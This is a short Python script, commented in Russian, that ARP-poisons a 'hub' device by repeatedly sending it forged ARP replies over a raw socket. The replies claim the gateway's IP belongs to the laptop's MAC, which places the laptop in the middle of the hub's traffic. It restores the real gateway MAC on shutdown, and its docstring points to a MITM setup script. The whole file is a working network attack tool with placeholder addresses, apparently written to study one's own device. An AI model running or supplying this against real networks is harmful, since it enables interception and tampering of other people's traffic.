#!/usr/bin/env python3
"""ARP-poison хаба: говорим хабу, что шлюз <ROUTER_IP> — это ноутбук.

Запускать от root (в проекте — через docker chroot, см. tools/mitm_up.sh).
При SIGTERM/SIGINT восстанавливает реальный MAC шлюза у хаба.
"""

from __future__ import annotations

import signal
import socket
import struct
import sys
import time

IFACE = "<IFACE>"
OUR_MAC = bytes.fromhex("<LAPTOP_MAC>")
HUB_IP = socket.inet_aton("<HUB_IP>")
HUB_MAC = bytes.fromhex("<HUB_WIFI_MAC>")
GW_IP = socket.inet_aton("<ROUTER_IP>")
GW_MAC = bytes.fromhex("<ROUTER_MAC>")

_stop = False


def _handle_signal(signum, frame):
    global _stop
    _stop = True


def arp_reply(dst_mac, sender_mac, sender_ip, target_mac, target_ip):
    eth = dst_mac + sender_mac + struct.pack("!H", 0x0806)
    arp = struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2)
    arp += sender_mac + sender_ip + target_mac + target_ip
    return eth + arp


def main() -> int:
    signal.signal(signal.SIGTERM, _handle_signal)
    signal.signal(signal.SIGINT, _handle_signal)
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
    s.bind((IFACE, 0))
    print("hub ARP poison started", flush=True)
    try:
        while not _stop:
            s.send(arp_reply(HUB_MAC, OUR_MAC, GW_IP, HUB_MAC, HUB_IP))
            time.sleep(0.3)
    finally:
        for _ in range(10):
            s.send(arp_reply(HUB_MAC, GW_MAC, GW_IP, HUB_MAC, HUB_IP))
            time.sleep(0.05)
        print("hub ARP restored", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
